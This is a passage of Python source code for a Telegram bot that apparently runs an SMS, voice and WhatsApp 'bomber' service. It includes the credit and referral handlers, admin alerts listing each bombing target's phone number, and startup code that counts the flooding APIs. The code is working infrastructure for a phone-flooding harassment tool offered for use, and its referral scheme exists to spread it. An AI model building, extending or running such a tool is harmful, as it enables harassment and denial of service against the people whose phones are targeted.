    bot.answer_callback_query(call.id)

@bot.message_handler(commands=['profile'])
def command_profile(message):
    """Handle /profile command"""
    handle_profile(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="profile"))

@bot.message_handler(commands=['refer'])
def command_refer(message):
    """Handle /refer command"""
    user_id = message.from_user.id
    ref_link = get_referral_link(user_id)
    
    keyboard = InlineKeyboardMarkup()
    keyboard.add(InlineKeyboardButton("📤 Share Link", url=f"https://t.me/share/url?url={ref_link}&text=Join%20this%20awesome%20SMS%20bomber%20bot!"))
    
    bot.send_message(
        message.chat.id,
        f"📈 *YOUR REFERRAL LINK*\n\n"
        f"🔗 `{ref_link}`\n\n"
        f"*How it works:*\n"
        f"• Share your link with friends\n"
        f"• When they join using your link\n"
        f"• You get *1 credit* automatically\n"
        f"• They get 2 starting credits\n\n"
        f"*Note:* Check /profile for your referral stats",
        parse_mode='Markdown',
        reply_markup=keyboard
    )

@bot.message_handler(commands=['credits'])
def command_credits(message):
    """Handle /credits command"""
    user_id = message.from_user.id
    user = get_user(user_id)
    
    if user:
        bot.send_message(
            message.chat.id,
            f"💎 *YOUR CREDITS*\n\n"
            f"Available: *{user[4]}*\n"
            f"Each bomb (2 hours): *1 credit*\n\n"
            f"*Credit System:*\n"
            f"• Credit deducted when bombing starts\n"
            f"• Even if stopped early\n"
            f"• Get more via /refer\n\n"
            f"*Note:* Admin can modify credits",
            parse_mode='Markdown'
        )
    else:
        bot.send_message(message.chat.id, "❌ User not found! Use /start first.")

@bot.message_handler(commands=['help'])
def command_help(message):
    """Handle /help command"""
    handle_help(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="help"))

@bot.message_handler(commands=['admin'])
def command_admin(message):
    """Handle /admin command"""
    handle_admin_panel(types.CallbackQuery(id="1", from_user=message.from_user, message=message, data="admin_panel"))

# ==================== NOTIFICATION CHECKER ====================
def check_admin_notifications():
    """Check for pending admin notifications"""
    while True:
        try:
            notifications = get_pending_admin_notifications()
            for notification in notifications:
                notification_id, user_id, target_number, start_time, notified = notification
                
                user_info = get_user(user_id)
                if user_info:
                    username = user_info[1] or "Unknown"
                    first_name = user_info[2] or "Unknown"
                    
                    for admin_id in ADMIN_IDS:
                        try:
                            bot.send_message(
                                admin_id,
                                f"🚨 *BOMBING ALERT*\n\n"
                                f"👤 User: {first_name} (@{username})\n"
                                f"🆔 ID: `{user_id}`\n"
                                f"🎯 Target: `{target_number}`\n"
                                f"⏰ Started: {start_time}",
                                parse_mode='Markdown'
                            )
                        except:
                            pass
                
                mark_notification_sent(notification_id)
        
        except:
            pass
        
        time.sleep(60)  # Check every minute

# ==================== REFERRAL CREDIT CHECKER ====================
def check_pending_referrals():
    """Check and claim pending referrals"""
    while True:
        try:
            with sqlite3.connect(DB_NAME) as conn:
                cursor = conn.cursor()
                
                # Get pending referrals where referred user is approved
                cursor.execute('''
                    SELECT r.referrer_id, r.referred_id 
                    FROM referrals r
                    JOIN users u ON r.referred_id = u.user_id
                    WHERE r.credit_claimed = 0 
                    AND u.is_approved = 1
                    LIMIT 10
                ''')
                pending_refs = cursor.fetchall()
                
                for referrer_id, referred_id in pending_refs:
                    # Claim credit
                    claim_referral_credit(referrer_id, referred_id)
                    
                    # Notify referrer
                    try:
                        referred_user = get_user(referred_id)
                        referred_name = referred_user[2] if referred_user else "Unknown"
                        
                        bot.send_message(
                            referrer_id,
                            f"🎉 *REFERRAL CREDIT EARNED!*\n\n"
                            f"User *{referred_name}* joined using your link!\n"
                            f"You received *1 credit*!\n"
                            f"Total credits now: *{get_user(referrer_id)[4]}*",
                            parse_mode='Markdown'
                        )
                    except:
                        pass
        
        except:
            pass
        
        time.sleep(30)  # Check every 30 seconds

# ==================== MAIN FUNCTION ====================
if __name__ == "__main__":
    # Initialize database
    init_db()
    
    # Set admin credits to 9999
    for admin_id in ADMIN_IDS:
        create_user(admin_id, "admin", "Admin")
        update_user_credits(admin_id, 9999 - 2)  # Start with 2, add 9997
    
    # Start background threads
    threading.Thread(target=check_admin_notifications, daemon=True).start()
    threading.Thread(target=check_pending_referrals, daemon=True).start()
    
    print("🤖 Bot starting...")
    print(f"📊 Total APIs: {TOTAL_APIS}")
    print(f"📱 SMS APIs: {len(SMS_APIS)}")
    print(f"📞 Voice APIs: {len(VOICE_APIS)}")
    print(f"💬 WhatsApp APIs: {len(WHATSAPP_APIS)}")
    print(f"⚡ Bot username: @{bot.get_me().username}")
    print(f"👑 Admin IDs: {ADMIN_IDS}")
    print(f"📢 Channel: {CHANNEL_ID}")
    
    # Start bot
    try:
        bot.infinity_polling()
    except Exception as e:
        print(f"❌ Bot error: {e}")
        time.sleep(5)